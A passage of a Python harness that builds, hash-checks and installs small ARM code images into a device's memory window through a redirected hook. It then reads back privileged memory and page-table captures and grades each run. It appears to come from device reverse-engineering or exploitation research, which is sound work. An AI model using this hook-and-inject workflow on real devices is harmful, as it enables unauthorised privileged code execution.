#: Memory-read round result codes (distinct from the earlier variants).
RC_MR_BASELINE = 110
RC_MR_STABILITY = 111
RC_MR_WRITE = 112
RC_MR_READBACK = 113
RC_MR_MERGED_NO_FREE = 114
RC_MR_MERGED_STATE = 115
RC_MR_MERGED_RESTORE = 116
RC_MR_PAYLOAD_NO_FREE = 117
RC_MR_PAYLOAD_CODE = 118
RC_MR_PAYLOAD_RESTORE = 119
RC_MR_POST_MOUNT = 120
RC_MR_FINAL = 121
RC_MR_INCONCLUSIVE = 122
RC_MR_ANOMALY = 123
RC_MR_RESTORE_FAILED = 124


def hook_block(target: int) -> list[int]:
    """The 16-byte +0x890 block with a chosen dword 1, neighbours preserved."""
    return [FAMILY[0], target, FAMILY[2], FAMILY[3]]


# --- T-249 memory-read payload helpers --------------------------------------
def mr_image() -> bytes:
    """The hash-pinned 584-byte memory-read image (installed verbatim)."""
    return b"".join(struct.pack("<I", w) for w in MR_IMAGE_WORDS)


def mr_install_blocks() -> list[list[int]]:
    """The 40 x 16-B install blocks: the image, then zero padding to 0x280."""
    words = list(MR_IMAGE_WORDS) + [0] * ((MR_IMAGE_SPAN - MR_IMAGE_LEN) // 4)
    return [words[4 * i:4 * i + 4] for i in range(MR_IMAGE_BLOCKS)]


def mr_request_check(mode: int, arg0: int, arg1: int, arg2: int = 0) -> int:
    """The request checksum the payload recomputes (mode + args + SALT)."""
    return (mode + arg0 + arg1 + arg2 + MR_SALT) & 0xFFFFFFFF


def mr_prestate_words(mode: int, arg0: int, arg1: int, arg2: int = 0) -> list[int]:
    """The 0x580-byte output region as the host prepares it at P1."""
    words = [0] * (MR_OUT_LEN // 4)
    words[MR_REQ_MAGIC_OFF // 4] = MR_REQ_MAGIC
    words[MR_REQ_MODE_OFF // 4] = mode & 0xFFFFFFFF
    words[MR_REQ_ARG0_OFF // 4] = arg0 & 0xFFFFFFFF
    words[MR_REQ_ARG1_OFF // 4] = arg1 & 0xFFFFFFFF
    words[MR_REQ_ARG2_OFF // 4] = arg2 & 0xFFFFFFFF
    words[MR_REQ_CHECK_OFF // 4] = mr_request_check(mode, arg0, arg1, arg2)
    words[MR_COUNTER_OFF // 4] = MR_SEED
    return words


def mr_prestate_blocks(mode: int, arg0: int, arg1: int, arg2: int = 0) -> list[list[int]]:
    words = mr_prestate_words(mode, arg0, arg1, arg2)
    return [words[4 * i:4 * i + 4] for i in range(MR_OUT_BLOCKS)]


def mr_blocks_flat(blocks: list[list[int]]) -> list[int]:
    flat: list[int] = []
    for b in blocks:
        flat.extend(int(w) & 0xFFFFFFFF for w in b)
    if len(flat) != MR_OUT_LEN // 4:
        raise ValueError(f"expected {MR_OUT_LEN // 4} output words, got {len(flat)}")
    return flat


def mr_expected_count(mode: int, arg1: int) -> int:
    if mode == 0:
        return 15
    if mode == 1:
        return arg1
    return arg1 // 4


def s1s_pairs(flat: list[int]) -> list[tuple[int, int]]:
    """Decode the emitted (index, descriptor) pairs from a capture.

    The 352-B data area is zeroed by the host pre-state and the payload writes
    only non-zero descriptors, so the first zero descriptor ends the run.
    """
    out: list[tuple[int, int]] = []
    base = MR_DATA_OFF // 4
    for k in range(S1S_PAIRS):
        idx = flat[base + S1S_PAIR_WORDS * k]
        desc = flat[base + S1S_PAIR_WORDS * k + 1]
        if desc == 0:
            break
        out.append((idx, desc))
    return out


def sparse_sweep(state, blocks, n, mode: int, arg0: int, arg1: int) -> dict:
    """T-268 mode 3: verify a sparse L1-dump capture and classify the round."""
    checks: list[dict] = []

    def add(name, ok, detail="", hard=True):
        checks.append({"name": name, "ok": bool(ok), "detail": detail, "hard": hard})

    if state is None or blocks is None:
        return {"label": "INCONCLUSIVE", "checks": [],
                "hard_failed": ["the read-back capture is incomplete"],
                "counter": 0, "count": 0, "sum": 0, "data": [], "pairs": [], "next": 0}
    counter = int(state[2]) & 0xFFFFFFFF
    res_state = int(state[3]) & 0xFFFFFFFF
    flat = mr_blocks_flat(blocks)
    total = flat[S1S_TOTAL_OFF // 4]
    total_sum = flat[S1S_SUM_OFF // 4]
    magic = flat[MR_RES_MAGIC_OFF // 4]
    resume = flat[S1S_RESUME_OFF // 4]
    nxt = flat[S1S_NEXT_OFF // 4]
    desc = flat[MR_RES_ARG1_OFF // 4 + 1]          # OUT+0x3C, RES_DESC
    pairs = s1s_pairs(flat)
    add("counter = seed + n (n >= 1)",
        n is not None and counter == (MR_SEED + n) & 0xFFFFFFFF,
        f"counter {counter:#010x}, n {n}")
    add("RES_STATE = 1 (the first invocation completed the scan)",
        res_state == MR_RES_DONE, f"state {res_state:#x}")
    add("RES_MAGIC = 0x52454144", magic == MR_RES_MAGIC, f"magic {magic:#010x}")
    add("RES_RESUME echoes the requested resume index", resume == arg0 & 0xFFFFFFFF,
        f"{resume:#x} / {arg0:#x}")
    add("RES_DESC is a 64-KB large page at 0x3F000000 with PL1 access",
        (desc & 0xFFFF0003) == 0x3F000001 and (desc & 0x30) != 0,
        f"RES_DESC {desc:#010x}")
    add("RES_DESC equals the static 0x3F005415", desc == MR2_DESC, f"{desc:#010x}",
        hard=False)
    add("every emitted index is a first-level index in [0, 2048)",
        all(0 <= i < S1S_ENTRIES for i, _d in pairs), f"{len(pairs)} pairs")
    add("the emitted indices are strictly increasing (scan order)",
        all(pairs[k][0] < pairs[k + 1][0] for k in range(len(pairs) - 1)))
    add("every emitted index is at or after the resume index",
        all(i >= (arg0 & 0xFFFFFFFF) for i, _d in pairs))
    add("no more than the 44-pair capacity was published", len(pairs) <= S1S_PAIRS,
        f"{len(pairs)} pairs")
    add("RES_TOTAL >= the pairs emitted this round", total >= len(pairs),
        f"total {total}, pairs {len(pairs)}")
    if nxt == S1S_RESUME_END:
        add("RES_NEXT = 2048: the scan reached the end of the table", True, "complete")
        if (arg0 & 0xFFFFFFFF) == 0:
            add("a complete resume-0 round emits exactly RES_TOTAL pairs",
                total == len(pairs), f"total {total}, pairs {len(pairs)}")
            add("RES_SUM = the checksum over the emitted descriptors (the whole table)",
                total_sum == (sum(d for _i, d in pairs) & 0xFFFFFFFF),
                f"{total_sum:#010x}")
    else:
        add("overflow: the round filled all 44 pairs", len(pairs) == S1S_PAIRS,
            f"{len(pairs)} pairs")
        add("RES_NEXT names the first non-zero index that did not fit",
            bool(pairs) and (arg0 & 0xFFFFFFFF) <= nxt < S1S_ENTRIES
            and nxt > pairs[-1][0],
            f"next {nxt:#x}, last emitted {pairs[-1][0] if pairs else '-'}")
    by_index = dict(pairs)
    add("the T-260 L1[0x3F0] = 0x3F006401 page-table descriptor is reproduced",
        by_index.get(0x3F0) == 0x3F006401, f"{by_index.get(0x3F0, 0):#010x}",
        hard=False)
    miss = [i for i in range(0x400, 0x420) if by_index.get(i) != ((i << 20) | 0x15406)]
    add("the T-260 L1[0x400..0x41F] identity sections are reproduced", not miss,
        f"missing/different: {[hex(i) for i in miss]}", hard=False)
    add("no descriptor below L1[0x10] (the T-260 low-VA faults)",
        not any(i < 0x10 for i, _d in pairs), "", hard=False)
    hard_failed = [c["name"] for c in checks if c["hard"] and not c["ok"]]
    structurally_empty = (res_state == 0 and magic != MR_RES_MAGIC and not pairs)
    if not hard_failed:
        label = "PASS"
    elif structurally_empty:
        label = "INCONCLUSIVE"
    else:
        label = "ANOMALY"
    return {"label": label, "checks": checks, "hard_failed": hard_failed,
            "counter": counter, "count": total, "sum": total_sum, "data": [],
            "pairs": pairs, "state": res_state, "magic": magic, "next": nxt}


def memread_sweep(state, blocks, n, mode: int, arg0: int, arg1: int) -> dict:
    """Verify the capture mechanically and classify the round.

    ``state`` is (SAVE_R0, SAVE_R1, COUNTER, RES_STATE) read at 0xC96; ``blocks``
    the 88 x 16-B sweep.  PASS requires the counter to be seed+n, the result
    block to be complete, the checksum to match the captured data and the echoes
    to match the host request.  A structurally empty capture is INCONCLUSIVE;
    anything else is ANOMALY.
    """
    if S1SREAD and mode == 3:
        return sparse_sweep(state, blocks, n, mode, arg0, arg1)
    checks: list[dict] = []

    def add(name, ok, detail="", hard=True):
        checks.append({"name": name, "ok": bool(ok), "detail": detail, "hard": hard})

    if state is None or blocks is None:
        return {"label": "INCONCLUSIVE", "checks": [],
                "hard_failed": ["the read-back capture is incomplete"],
                "counter": 0, "count": 0, "sum": 0, "data": []}
    counter = int(state[2]) & 0xFFFFFFFF
    res_state = int(state[3]) & 0xFFFFFFFF
    flat = mr_blocks_flat(blocks)
    count = flat[MR_RES_COUNT_OFF // 4]
    total = flat[MR_RES_SUM_OFF // 4]
    magic = flat[MR_RES_MAGIC_OFF // 4]
    echo0 = flat[MR_RES_ARG0_OFF // 4]
    echo1 = flat[MR_RES_ARG1_OFF // 4]
    want_count = mr_expected_count(mode, arg1)
    data = flat[MR_DATA_OFF // 4: MR_DATA_OFF // 4 + min(count, (MR_OUT_LEN - MR_DATA_OFF) // 4)]
    add("counter = seed + n (n >= 1)", n is not None and counter == (MR_SEED + n) & 0xFFFFFFFF,
        f"counter {counter:#010x}, n {n}")
    add("RES_STATE = 1 (the first invocation completed the request)",
        res_state == MR_RES_DONE, f"state {res_state:#x}")
    add("RES_MAGIC = 0x52454144", magic == MR_RES_MAGIC, f"magic {magic:#010x}")
    if M2SREAD and mode == 2:
        # T-300: the strap variant -- the count is the UNITS read at the
        # entry's native width; the sum is over the unit VALUES (recovered
        # from the packed data bytes), not the data words.
        ent = next(((b, p, w, a) for b, p, w, a in MR2S_ENTRIES
                    if b == (arg0 & 0xFFFFFFFF) and p == arg1), None)
        add("the request matches an m2s whitelist entry exactly (the padded len)",
            ent is not None, f"arg0 {arg0:#x} arg1 {arg1:#x}")
        if ent is not None:
            _b, _pad, _w, _act = ent
            units = _act // _w
            raw = b"".join(int(x & 0xFFFFFFFF).to_bytes(4, "little")
                           for x in data[:(_act + 3) // 4])[:_act]
            vals = [int.from_bytes(raw[i * _w:(i + 1) * _w], "little")
                    for i in range(units)]
            add("RES_COUNT = the ACTUAL units read at the native width",
                count == units, f"count {count}, units {units}")
            add("RES_SUM = the sum over the actual unit values",
                (sum(vals) & 0xFFFFFFFF) == total,
                f"sum {total:#010x} vs {sum(vals) & 0xFFFFFFFF:#010x}")
        else:
            add("RES_COUNT/RES_SUM skipped (no matching entry)", True, "",
                hard=False)
    else:
        add("RES_COUNT = the requested word count", count == want_count,
            f"count {count}, expected {want_count}")
        add("RES_SUM = the checksum over the captured data",
            len(data) == count and (sum(data) & 0xFFFFFFFF) == total,
            f"sum {total:#010x}")
    if (M4READ or M4CREAD or M4IREAD) and mode == 4:
        # T-289: +0x34/+0x38/+0x3C are RES_OBS_L1 / RES_CPSR / RES_L1_POST
        obs_l1 = flat[MR_RES_ARG0_OFF // 4]
        cpsr = flat[MR_RES_ARG1_OFF // 4]
        l1_post = flat[15]
        add("RES_OBS_L1 == 0 (no live low mapping before the write)", obs_l1 == 0,
            f"{obs_l1:#010x}")
        add("RES_L1_POST == 0 (the unmap verified by read-back)", l1_post == 0,
            f"{l1_post:#010x}")
        add("RES_CPSR mode field is PL1 System (the hook context)",
            (cpsr & 0x1F) == 0x1F, f"{cpsr:#010x}")
        add("RES_CPSR is the measured hook context 0x6000001F", cpsr == 0x6000001F,
            f"{cpsr:#010x}", hard=False)
        add("RES_COUNT = 88 (the fixed vectors read)", count == MR4_COUNT,
            f"count {count}")
    else:
        add("RES_ARG0/RES_ARG1 echo the request", (echo0, echo1) == (arg0 & 0xFFFFFFFF, arg1 & 0xFFFFFFFF),
            f"echo {echo0:#010x}/{echo1:#010x}")
    if M2READ and mode == 2:
        desc = flat[15]                     # OUT+0x3c, RES_DESC
        add("RES_DESC is a 64-KB large page at 0x3F000000 with PL1 access",
            (desc & 0xFFFF0003) == 0x3F000001 and (desc & 0x30) != 0,
            f"RES_DESC {desc:#010x}")
        add("RES_DESC equals the static 0x3F005415", desc == MR2_DESC,
            f"{desc:#010x}", hard=False)
        add("RES_COUNT = the requested word count (>= 1)", count >= 1, f"count {count}")
    if M2WREAD and mode == 2:
        # T-288: +0x3C carries the whitelist loop's end marker (src+len); the
        # window's RES_DESC checks do not apply (this variant reads the
        # identity-mapped 0x40000xxx section, not the window page).
        endmark = flat[15]
        want_end = (arg0 + arg1) & 0xFFFFFFFF
        add("the +0x3C end marker == src+len (the whitelist loop's scratch)",
            endmark == want_end, f"{endmark:#010x} vs {want_end:#010x}")
    if mode == 1 and count == MR1_ARG1:
        add("the duplicated L1[0x40E] word agrees (DATA[0x1F] == DATA[0x31])",
            data[0x1F] == data[0x31], f"{data[0x1F]:#010x} / {data[0x31]:#010x}")
    if mode == 0 and count >= 1:
        add("the captured CPSR mode field is 0x1F (System, PL1)",
            (data[0] & 0x1F) == 0x1F, f"CPSR {data[0]:#010x}")
    hard_failed = [c["name"] for c in checks if c["hard"] and not c["ok"]]
    structurally_empty = (res_state == 0 and magic != MR_RES_MAGIC and count == 0)
    if (((M4READ or M4CREAD or M4IREAD) and mode == 4) or
            (M2WREAD and mode == 2) or (M2SREAD and mode == 2)) and \
            res_state in (0xE0, 0xE1, 0xE2, 0xE3, 0xE4, 0xE5):
        label = "REFUSED"    # T-289/T-288: the payload refused before any table write
    elif not hard_failed:
        label = "PASS"
    elif structurally_empty:
        label = "INCONCLUSIVE"
    else:
        label = "ANOMALY"
    return {"label": label, "checks": checks, "hard_failed": hard_failed,
            "counter": counter, "count": count, "sum": total, "data": data,
            "state": res_state, "magic": magic}


def memread_result_line(sweep: dict) -> str:
    label = sweep["label"]
    base = (f"counter {sweep['counter']:#010x}, words {sweep['count']}, "
            f"sum {sweep['sum']:#010x}")
    if label == "PASS":
        return f"ROUND RESULT: MEMREAD PASS - {base}"
    if label == "INCONCLUSIVE":
        return (f"ROUND RESULT: MEMREAD INCONCLUSIVE - {base}; the payload ran but the "
                "capture is not usable (re-plan; do not retry blindly)")
    if label == "REFUSED":
        return (f"ROUND RESULT: MEMREAD REFUSED - state {sweep.get('state'):#x} "
                "(the payload refused before any table write); stop, record, "
                "re-derive - do not retry")
    return ("ROUND RESULT: MEMREAD ANOMALY - " + "; ".join(sweep["hard_failed"])
            + f" ({base}); stop, capture the numbers, do not run another pop")

def log(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}")

def _emit(kind: str, op: int = 0, params: list[int] | None = None, comment: str = "") -> None:
    """One machine-readable plan/command line plus an optional comment."""
    if kind == "CMD":
        line = f"CMD op=0x{op:04X}"
        for i, p in enumerate(params or [], start=1):
            line += f" p{i}=0x{p:08X}"
    else:
        line = f"# {kind}"
    if comment:
        line += f"  ; {comment}"
    print(line)

def _check_image() -> int:
    if len(PAYLOAD) != 32:
        print(f"FAIL: payload length {len(PAYLOAD)} != 32")
        return 1
    sha = hashlib.sha256(PAYLOAD).hexdigest()
    print(f"payload words: {' '.join(f'{w:08X}' for w in PAYLOAD_WORDS)}")
    print(f"payload bytes: {PAYLOAD.hex()}")
    print(f"payload sha256: {sha}")
    if sha != PAYLOAD_SHA256:
        print(f"FAIL: SHA-256 differs from the recorded {PAYLOAD_SHA256}")
        return 1
    if PLACE_VA % 4 != 0:
        print(f"FAIL: entry {PLACE_VA:#x} is not A32-aligned")
        return 1
    if TAIL_TARGET & 1:
        print("FAIL: tail target has bit 0 set (Thumb)")
        return 1
    if PLACE_VA + 8 + 12 != PLACE_VA + 0x14:
        print("FAIL: lit_ctr offset")
        return 1
    if PLACE_VA + 0x10 + 8 + 0 != PLACE_VA + 0x18:
        print("FAIL: lit_orig offset")
        return 1
    print("image checks PASS")
    return 0


# --- T-245 read-out image and output region ---------------------------------
def readout_image() -> bytes:
    """The hash-pinned 0x118-byte read-out image (installed verbatim)."""
    return b"".join(struct.pack("<I", w) for w in RO_IMAGE_WORDS)


def readout_install_blocks() -> list[list[int]]:
    """The 18 x 16-B install blocks (the image, then 8 B of zero padding)."""
    words = list(RO_IMAGE_WORDS) + [0] * ((RO_INSTALL_LEN - RO_CODE_LEN) // 4)
    return [words[4 * i:4 * i + 4] for i in range(RO_CODE_BLOCKS)]


def readout_prestate_words() -> list[int]:
    """The output region as the host writes it at P1: zeros except the counter seed.

    The seed word is the only non-zero word, so MAGIC == 0 and INDEX == 0 are the
    unambiguous "the payload has not run" markers.
    """
    words = [0] * (RO_OUT_LEN // 4)
    words[RO_COUNTER_WORD] = RO_SEED
    return words


def readout_prestate_blocks() -> list[list[int]]:
    words = readout_prestate_words()
    return [words[4 * i:4 * i + 4] for i in range(RO_OUT_BLOCKS)]


def readout_blocks_flat(blocks: list[list[int]]) -> list[int]:
    """Flatten a 26 x 4-word capture into the region's 104 words (word order)."""
    flat: list[int] = []
    for b in blocks:
        flat.extend(int(w) & 0xFFFFFFFF for w in b)
    if len(flat) != RO_OUT_LEN // 4:
        raise ValueError(f"expected {RO_OUT_LEN // 4} output words, got {len(flat)}")
    return flat


def _check_image_readout() -> int:
    """Verify the read-out image, its tiling and its literal/branch arithmetic."""
    img = readout_image()
    sha = hashlib.sha256(img).hexdigest()
    print(f"readout image: {len(RO_IMAGE_WORDS)} words, {len(img)} B, "
          f"{RO_CODE_BLOCKS} x 16-B install blocks, entry {RO_A_VA:#010x}")
    print(f"readout image sha256: {sha}")
    fails: list[str] = []

    def need(ok: bool, msg: str) -> None:
        if not ok:
            fails.append(msg)

    need(len(img) == RO_CODE_LEN, f"image length {len(img)} != {RO_CODE_LEN}")
    need(sha == RO_IMAGE_SHA256, "SHA-256 differs from the T-245 pin")
    need(RO_A_VA % 4 == 0, "entry is not A32-aligned")
    need(RO_A_OFF % 4 == 2, "window offset is not 2 mod 4 (0x9FE expected)")
    need(RO_A_OFF >= RECORD_HI, "the code would be written below the COLDDATA record")
    need(RO_A_OFF + RO_INSTALL_LEN <= RO_OUT_OFF,
         "the 18-block install would overlap the output region")
    need(RO_OUT_OFF >= RECORD_HI, "the output region would be written below 0x400")
    need(RO_OUT_OFF + RO_OUT_LEN <= WINDOW_OFF_MAX,
         "the output region leaves the 16-bit window")
    # the window base REC_BASE is 2 mod 4, so alignment is a VA property: every
    # 0xBFE + 16i read must land on a 16-B boundary in VA space.
    need(RO_OUT_VA % 16 == 0 and RO_OUT_LEN % 16 == 0,
         "the output region is not 16-B aligned in VA space")
    need((RO_OUT_VA + RO_OUT_LEN) % 16 == 0, "the output region end is not 16-B aligned")
    need(RO_OUT_OFF + RO_OUT_LEN <= 0x0D9E,
         "the output region exceeds the T-245 extent [0xBFE, 0xD9E)")

    # every PC-relative literal load: target inside the pool, value recomputed
    loads = 0
    for i, w in enumerate(RO_IMAGE_WORDS):
        if (w & 0x0F7F0000) == 0x051F0000 and ((w >> 12) & 0xF) != 15:
            va = RO_A_VA + 4 * i
            target = va + 8 + (w & 0xFFF)
            loads += 1
            if not (RO_A_VA + 0xFC <= target < RO_A_VA + RO_CODE_LEN):
                fails.append(f"literal load at {va:#x} -> {target:#x} outside the pool")
                continue
            if (target - RO_A_VA) % 4:
                fails.append(f"literal load at {va:#x} targets an unaligned word")
    # 7 data literal loads (VFS is loaded twice) + the tail LDR pc
    need(loads == 7, f"{loads} PC-relative data literal loads, expected 7")

    # the two conditional branches stay inside the image
    branches = 0
    for i, w in enumerate(RO_IMAGE_WORDS):
        if (w >> 25) & 7 == 5 and (w >> 28) & 0xF != 0xF:
            va = RO_A_VA + 4 * i
            off = w & 0xFFFFFF
            if off & 0x800000:
                off -= 1 << 24
            tgt = va + 8 + 4 * off
            branches += 1
            need(RO_A_VA <= tgt < RO_A_VA + RO_CODE_LEN,
                 f"branch at {va:#x} -> {tgt:#x} outside the image")
    need(branches == 2, f"{branches} conditional branches, expected 2")
    need(RO_IMAGE_WORDS[9] == 0x2A000032 and RO_IMAGE_WORDS[18] == 0x1A000013,
         "the bhs/bne encodings drifted")

    # the tail-branch and the 7 literals
    need(RO_IMAGE_WORDS[63] == TAIL_TARGET, "the tail literal is not 0x4005B90C")
    need(RO_IMAGE_WORDS[63] & 1 == 0, "the tail target has bit 0 set (Thumb)")
    need(RO_IMAGE_WORDS[64] == RO_A_VA + 0x388, "the &COUNTER literal drifted")
    need(RO_IMAGE_WORDS[65] == RO_A_VA + 0x38C, "the &INDEX literal drifted")
    need(RO_IMAGE_WORDS[66] == RO_A_VA + 0x390, "the &LAST literal drifted")
    need(RO_IMAGE_WORDS[67] == RO_OUT_VA, "the OUT literal drifted")
    need(RO_IMAGE_WORDS[68] == 0x40E4E8A0, "the VFS literal drifted")
    need(RO_IMAGE_WORDS[69] == RO_MAGIC, "the MAGIC literal drifted")
    for w in (RO_IMAGE_WORDS[64], RO_IMAGE_WORDS[65], RO_IMAGE_WORDS[66], RO_IMAGE_WORDS[67]):
        need(RO_OUT_VA <= w < RO_OUT_VA + RO_OUT_LEN,
             f"literal {w:#010x} is outside the output region")

    # the install blocks tile the image + padding to 0xB1E
    blocks = readout_install_blocks()
    need(len(blocks) == RO_CODE_BLOCKS, "the install block count drifted")
    need([w for b in blocks for w in b][:len(RO_IMAGE_WORDS)] == list(RO_IMAGE_WORDS),
         "the install blocks do not start with the image")
    need([w for b in blocks for w in b][len(RO_IMAGE_WORDS):] == [0, 0],
         "the install padding is not two zero words")
    pre = readout_prestate_blocks()
    need(len(pre) == RO_OUT_BLOCKS and sum(w != 0 for b in pre for w in b) == 1,
         "the output pre-state is not zeros + the counter seed")
    need(pre[RO_COUNTER_WORD // 4][RO_COUNTER_WORD % 4] == RO_SEED,
         "the pre-state seed is not at 0xD86")

    for msg in fails:
        print(f"FAIL: {msg}")
    if fails:
        return 1
    print("readout image checks PASS")
    return 0


def _check_image_memread() -> int:
    """Verify the T-249 memory-read image, its tiling, literals and request block."""
    img = mr_image()
    sha = hashlib.sha256(img).hexdigest()
    print(f"memread image: {len(MR_IMAGE_WORDS)} words, {len(img)} B, "
          f"{MR_IMAGE_BLOCKS} x 16-B install blocks, entry {MR_A_VA:#010x}")
    print(f"memread image sha256: {sha}")
    fails: list[str] = []

    def need(ok: bool, msg: str) -> None:
        if not ok:
            fails.append(msg)

    need(len(img) == MR_IMAGE_LEN, f"image length {len(img)} != {MR_IMAGE_LEN}")
    need(sha == MR_IMAGE_SHA256, "SHA-256 differs from the T-249 pin")
    need(MR_A_VA % 4 == 0, "entry is not A32-aligned")
    need(MR_A_OFF % 4 == 2, "window offset is not 2 mod 4")
    need(MR_A_OFF >= RECORD_HI, "the code would be written below the COLDDATA record")
    if MR_A_OFF < MR_OUT_OFF:
        need(MR_A_OFF + MR_IMAGE_SPAN <= MR_OUT_OFF, "the code install would overlap the output region")
    else:
        need(MR_OUT_OFF + MR_OUT_LEN <= MR_A_OFF, "the code install would overlap the output region")
    need(MR_OUT_VA % 16 == 0 and MR_OUT_LEN % 16 == 0,
         "the output region is not 16-B aligned")
    need(MR_OUT_OFF + MR_OUT_LEN <= WINDOW_OFF_MAX,
         "the output region leaves the 16-bit window")
    need(MR_OUT_OFF + MR_OUT_LEN <= 0x1216,
         "the output region exceeds the censused gap")
    need(MR_DATA_OFF + MR_CHUNK <= MR_OUT_LEN, "the chunk exceeds the data area")
    need(MR_MAX_ENTRIES * 4 <= MR_OUT_LEN - MR_DATA_OFF,
         "the mode-1 entry cap exceeds the data area")
    if M2SREAD:
        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN, "the m2s image length drifted")
        need(MR_IMAGE_SPAN == MR2S_IMAGE_SPAN, "the m2s install span drifted")
        need(MR_IMAGE_LEN <= MR_IMAGE_SPAN, "the m2s image exceeds its install span")
        need(MR_A_OFF + MR_IMAGE_SPAN <= 0x1216,
             "the m2s install leaves the censused gap")
        need(MR_IMAGE_WORDS[76:92] == MR2S_TABLE_WORDS,
             "the m2s table words drifted")
        _ri = MR_IMAGE_WORDS.index(0x4005B90C)
        need(_ri == len(MR_IMAGE_WORDS) - 11
             and MR_IMAGE_WORDS[_ri - 2] == 0xE59FF000
             and MR_IMAGE_WORDS[_ri - 1] == 0xE320F000,
             "the m2s tail/pool adjacency drifted")
    if L1READ:
        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN, "the L1-read image length drifted")
        need(MR_DATA_OFF + 4 * MR1_ARG1 <= MR_OUT_LEN, "the L1-read capture exceeds the output")
        need(all(MR1_ARG0 <= va < 0x3F005080 for va, _c in MR1_SPANS),
             "an L1-read span left the table")
    if M2READ:
        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN, "the mode-2 image length drifted")
        need(MR2_MAXLEN == MR_OUT_LEN - MR_DATA_OFF,
             "the mode-2 cap is not the data-area capacity")
        need(MR_DATA_OFF + MR2_MAXLEN == MR_OUT_LEN, "the mode-2 capture exceeds the output")
        need(MR2_PAGE <= MR2_SRC < MR2_PAGE + MR2_PAGE_LEN, "the mode-2 target left the page")
        need(MR2_L2_VA in range(MR2_PAGE, MR2_PAGE + MR2_PAGE_LEN),
             "the L2 read left the mode-2 page")
    if M2WREAD:
        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN, "the m2w image length drifted")
        need(MR_IMAGE_LEN == MR2W_IMAGE_LEN, "the m2w image is not the pinned length")
        need(MR_POOL_WORDS == 11, "the m2w pool size drifted")
        want_tbl = [w for lo, hi in MR2W_RANGES for w in (lo, hi)]
        need(list(MR_IMAGE_WORDS[50:58]) == want_tbl,
             "the m2w whitelist table drifted from the owner's four ranges")
        need(MR_IMAGE_WORDS[101] == MR_B_A_VA + 4 * 50,
             "the m2w table literal is not the table VA at pool[101]")
        need(MR_IMAGE_WORDS[33] == 0xE59F0108,
             "the m2w table load is not the pool[101] literal form")
        need(MR_IMAGE_WORDS[45] == 0xE59C3038,
             "the m2w counter load must be ldr r3,[ip,#0x38] -- the ip-invariant pin "
             "(the 2026-12-02 external-review bug was E59CC038 = ldr ip)")
        need(MR_IMAGE_WORDS[47] == 0xE58C3038,
             "the m2w count store-back must be str r3,[ip,#0x38] -- without it the "
             "count slot never decrements and the refusal path is unreachable")
        need(MR_IMAGE_WORDS[48] == 0x1AFFFFF4, "the m2w loop-back branch drifted")
        need(MR_IMAGE_WORDS[44] == 0x2A00000C, "the m2w pass branch drifted")
        need(MR_IMAGE_WORDS[49] == 0xEA000022, "the m2w refusal branch drifted")
        want_pref = list(MR2_IMAGE_WORDS[:33])
        for _i, _w in ((0, 0xE59FC17C), (6, 0xE59F2168), (10, 0xE59F215C),
                       (22, 0xE59F0130)):
            want_pref[_i] = _w
        need(list(MR_IMAGE_WORDS[:33]) == want_pref,
             "the m2w prefix drifted from the mode-2 image (the four pool-offset "
             "literals are the only permitted deltas)")
        need(list(MR_IMAGE_WORDS[58:101]) == list(MR2_IMAGE_WORDS[57:100]),
             "the m2w suffix drifted from the mode-2 image")
        need(list(MR_IMAGE_WORDS[96:101]) == list(MR2_IMAGE_WORDS[95:100])
             and list(MR_IMAGE_WORDS[102:]) == list(MR2_IMAGE_WORDS[101:]),
             "the m2w pool drifted outside the table literal")
    if M4CREAD:
        W = MR_IMAGE_WORDS
        need(len(W) * 4 == MR_IMAGE_LEN == MR4C_IMAGE_LEN,
             "the m4c image length drifted")
        need(MR_POOL_WORDS == 7, "the m4c pool size drifted")
        need(W[18] == 0xE3A00801, "the m4c page-bound load drifted")
        need(W[19] == 0xE2813E16, "the m4c end computation drifted")
        need(W[21] == 0x8A000045, "the m4c page-bound refusal drifted")
        need(W[22] == 0xE58C303C, "the m4c end stash drifted")
        need(W[61] == 0xE59C1008, "the m4c copy start drifted")
        need(W[63] == 0xE59C203C and W[64] == 0xE1510002 and W[65] == 0x2A000003,
             "the m4c loop head drifted")
        need(W[69] == 0xEAFFFFF8, "the m4c back-branch drifted")
        # the generic SHA-256 pin above guarantees the exact bytes; these pins
        # name the patched window + the loop so a drift is diagnosable
        need(W[0] == 0xE59FC188, "the m4c OUT literal adjustment drifted")
        need(W[6] == 0xE59F2174 and W[8] == 0x1A000055
             and W[17] == 0x1A000049, "the m4c crossing adjustments drifted")
        need(W[62:63] == list(MR4_IMAGE_WORDS[62:63]), "the m4c checksum init drifted")
        need(W[66:69] == list(MR4_IMAGE_WORDS[65:68]), "the m4c loop body drifted")
        need(sum(1 for w in W if w == 0x4005B90C) == 1, "the m4c tail literal count")
    if M4IREAD:
        W = MR_IMAGE_WORDS
        need(len(W) * 4 == MR_IMAGE_LEN == MR4I_IMAGE_LEN,
             "the m4i image length drifted")
        need(MR_POOL_WORDS == 7, "the m4i pool size drifted")
        need(MR_A_OFF + MR_IMAGE_SPAN <= 0x1216,
             "the code span exceeds the censused gap (the m4i growth check)")
        need(list(W[66:]) == list(MR4_IMAGE_WORDS[60:]),
             "the m4i tail drifted from the mode-4 image")
        need(W[60] == 0xE3A00D05 and W[61] == 0xEE070F3E
             and W[62] == 0xE2500040 and W[63] == 0x2AFFFFFC
             and W[64] == 0xF57FF04F and W[65] == 0xF57FF06F,
             "the m4i DCCIMVAC sweep drifted (the six-line down-counter)")
        need((W[61] >> 16) & 0xF == 7 and (W[61] & 0xF) == 14
             and ((W[61] >> 5) & 7) == 1 and ((W[61] >> 12) & 0xF) == 0,
             "the m4i sweep word is not DCCIMVAC c7,c14,1 with r0")
        need(sum(1 for w in W if (w >> 24) == 0xEE and (w & 0xF) == 14
                 and ((w >> 16) & 0xF) == 7) == 1,
             "the m4i must add exactly ONE c7,c14,1 CP15 word")
        for _i, _w in ((0, 0xE59FC19C), (6, 0xE59F2188), (8, 0x1A00005A),
                       (17, 0x1A00004E), (20, 0x1A00004B), (23, 0x1A000048),
                       (25, 0xE59F3140), (28, 0x1A000043), (32, 0x1A00003F),
                       (36, 0x1A00003B), (37, 0xE59F1120), (43, 0x1A000034),
                       (46, 0xE59F30F0), (51, 0x1A00002C), (52, 0xE59F20DC)):
            need(W[_i] == _w, f"the m4i shifted head word {_i} drifted")
    if M4READ:
